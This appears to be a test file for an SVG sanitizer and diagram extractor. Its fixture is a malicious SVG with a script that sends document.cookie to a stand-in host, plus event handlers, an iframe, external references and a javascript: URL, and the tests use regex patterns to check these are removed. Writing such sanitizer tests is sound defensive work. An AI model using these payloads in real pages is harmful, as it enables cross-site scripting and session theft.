import assert from "node:assert/strict";
import { test } from "node:test";
import createDOMPurify from "dompurify";
import { JSDOM } from "jsdom";
import { splitDiagrams } from "../src/diagrams/extract.ts";
import { sanitizeSvg, svgDataUrl } from "../src/diagrams/sanitize.ts";

const purifier = () => createDOMPurify(new JSDOM("").window as unknown as Window & typeof globalThis);

/** The fixture of the acceptance test (blueprint 16, stage 5): script, foreignObject, onload, external href. */
const malicious = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="100" onload="fetch('https://evil.example/x')">
  <script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
  <foreignObject width="100" height="50"><div xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/pixel.png" onerror="alert(1)"/><iframe src="https://evil.example"></iframe></div></foreignObject>
  <a xlink:href="https://evil.example/click"><rect width="40" height="40" fill="red" onclick="alert(2)"/></a>
  <image href="https://evil.example/tracker.png" width="10" height="10"/>
  <use href="https://evil.example/sprite.svg#icon"/>
  <use xlink:href="#local"/>
  <style>@import url("https://evil.example/font.css"); rect { fill: url(https://evil.example/paint) }</style>
  <rect id="local" width="20" height="20" style="fill: blue; background: url(https://evil.example/bg.png)"/>
  <animate attributeName="href" values="javascript:alert(3)"/>
  <circle cx="50" cy="50" r="10" fill="green"/>
  <text x="5" y="90">Visible label</text>
</svg>`;

test("a malicious SVG loses everything that could run or reach out and keeps the picture", () => {
  const clean = sanitizeSvg(malicious, purifier());
  assert.ok(clean.startsWith("<svg"));
  for (const bad of [/<script/i, /foreignObject/i, /\bon\w+\s*=/i, /<iframe/i, /<image/i, /<animate/i, /evil\.example/i, /javascript:/i, /@import/i, /<a[\s>]/i]) {
    assert.doesNotMatch(clean, bad, `must not contain ${bad}`);
  }
  assert.match(clean, /<circle/);
  assert.match(clean, /Visible label/);
});

test("an ordinary picture keeps its shapes, text and styles", () => {
  const picture = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 50"><style>.box { fill: #eef; stroke: #336 }</style><defs><marker id="arrow"><path d="M0,0 L4,2 L0,4"/></marker></defs><rect class="box" x="5" y="5" width="40" height="20" style="fill: blue"/><path d="M10,40 L90,40" marker-end="url(#arrow)"/><text x="50" y="45">Label</text></svg>`;
  const clean = sanitizeSvg(picture, purifier());
  for (const kept of [/<rect/, /\.box/, /fill: ?blue/, /url\(#arrow\)/, /Label/, /viewBox="0 0 100 50"/]) assert.match(clean, kept);
});

test("what is not an SVG is refused, and the picture is only ever handed out as an image URL", () => {
  assert.equal(sanitizeSvg("<div onclick=alert(1)>hi</div>", purifier()), "");
  assert.equal(sanitizeSvg("<script>alert(1)</script>", purifier()), "");
  assert.match(svgDataUrl("<svg/>"), /^data:image\/svg\+xml;charset=utf-8,/);
});

test("diagrams are found in fenced blocks and as bare SVG, and their source is kept", () => {
  const text = "Here is the flow:\n```mermaid\ngraph TD\n  A-->B\n```\nand a picture <svg width=\"1\"><rect/></svg> done.\n```svg\n<svg><circle/></svg>\n```";
  const segments = splitDiagrams(text);
  assert.deepEqual(segments.map((s) => (s.kind === "text" ? "text" : s.format)), ["text", "mermaid", "text", "svg", "text", "svg"]);
  assert.equal(segments[1]!.kind === "diagram" && segments[1]!.source, "graph TD\n  A-->B");
  assert.equal(splitDiagrams("no diagrams, just ```js\ncode\n```").length, 1);
});
